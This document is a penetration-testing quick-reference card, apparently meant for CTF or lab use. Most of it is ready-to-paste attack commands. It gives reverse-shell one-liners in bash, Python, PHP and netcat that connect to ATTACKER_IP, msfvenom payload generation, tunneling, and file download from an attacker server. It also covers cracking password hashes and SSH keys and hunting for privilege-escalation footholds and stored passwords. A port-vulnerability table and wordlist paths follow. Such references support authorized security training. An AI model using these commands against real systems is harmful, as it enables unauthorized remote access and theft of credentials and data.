## Quick Reference Card

### Essential One-Liners

```bash
# Reverse Shells
bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",PORT));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")'
php -r '$sock=fsockopen("ATTACKER_IP",PORT);exec("/bin/sh -i <&3 >&3 2>&3");'
nc -e /bin/sh ATTACKER_IP PORT

# Stabilize Shell
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm
# Press Ctrl+Z
stty raw -echo; fg

# Port Forwarding & Tunneling
ssh -L LOCAL_PORT:TARGET:TARGET_PORT user@pivot_host
ssh -D 9050 user@pivot_host  # SOCKS proxy
chisel server -p 8000 --reverse
chisel client ATTACKER_IP:8000 R:socks

# File Transfer
# Python HTTP Server
python3 -m http.server 8000

# Download on target
wget http://ATTACKER_IP:8000/file
curl http://ATTACKER_IP:8000/file -o file

# Base64 transfer (when no wget/curl)
# On attacker
base64 file.txt
# On target
echo "BASE64_STRING" | base64 -d > file.txt

# SMB Server
impacket-smbserver share $(pwd) -smb2support
# On Windows target
copy \\ATTACKER_IP\share\file.exe .

# Netcat file transfer
# Receiver
nc -lvnp 4444 > file
# Sender
nc TARGET_IP 4444 < file

# Password Cracking Quick Commands
# Unshadow
unshadow passwd shadow > unshadowed.txt
john unshadowed.txt --wordlist=/usr/share/wordlists/rockyou.txt

# Crack zip
fcrackzip -u -D -p /usr/share/wordlists/rockyou.txt file.zip

# SSH key crack
ssh2john id_rsa > ssh_hash
john ssh_hash --wordlist=/usr/share/wordlists/rockyou.txt

# Generate Payloads
# Reverse shell
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f exe -o shell.exe
msfvenom -p linux/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f elf -o shell.elf
msfvenom -p php/meterpreter/reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f raw -o shell.php

# Enumeration Quick Commands
# Find writable directories
find / -writable -type d 2>/dev/null

# Find SUID
find / -perm -4000 -type f 2>/dev/null

# Find files with capabilities
getcap -r / 2>/dev/null

# Search for passwords in files
grep -r -i "password" /home 2>/dev/null
grep -r -i "pass" /var/www 2>/dev/null

# List sudo permissions
sudo -l

# Current user info
id
whoami
groups

# Network connections
netstat -ano
ss -tulpn

# Windows enumeration
systeminfo
net user
net localgroup administrators
wmic qfe  # Installed patches
```

### Common Ports Reference

| Port | Service | Common Vulnerabilities |
|------|---------|----------------------|
| 21 | FTP | Anonymous login, outdated versions |
| 22 | SSH | Weak credentials, outdated versions |
| 23 | Telnet | Cleartext credentials |
| 25 | SMTP | Email harvesting, relay |
| 53 | DNS | Zone transfer, cache poisoning |
| 80 | HTTP | Web vulnerabilities (OWASP Top 10) |
| 110 | POP3 | Cleartext credentials |
| 139/445 | SMB | EternalBlue, NULL sessions |
| 143 | IMAP | Cleartext credentials |
| 443 | HTTPS | SSL/TLS vulnerabilities, web exploits |
| 1433 | MSSQL | SQL injection, weak credentials |
| 1521 | Oracle | TNS poisoning, default credentials |
| 3306 | MySQL | SQL injection, weak credentials |
| 3389 | RDP | BlueKeep, weak credentials |
| 5432 | PostgreSQL | SQL injection, weak credentials |
| 5900 | VNC | Weak/no authentication |
| 6379 | Redis | Unauthenticated access |
| 8080 | HTTP Alt | Web vulnerabilities |
| 27017 | MongoDB | Unauthenticated access |

### Common Wordlists (Kali Linux)

```bash
# Passwords
/usr/share/wordlists/rockyou.txt
/usr/share/wordlists/fasttrack.txt

# Directories/Files
/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
/usr/share/wordlists/dirb/common.txt

# Subdomains
/usr/share/wordlists/amass/subdomains-top1mil.txt

# Usernames
/usr/share/seclists/Usernames/Names/names.txt

# Fuzzing
/usr/share/seclists/Fuzzing/
```
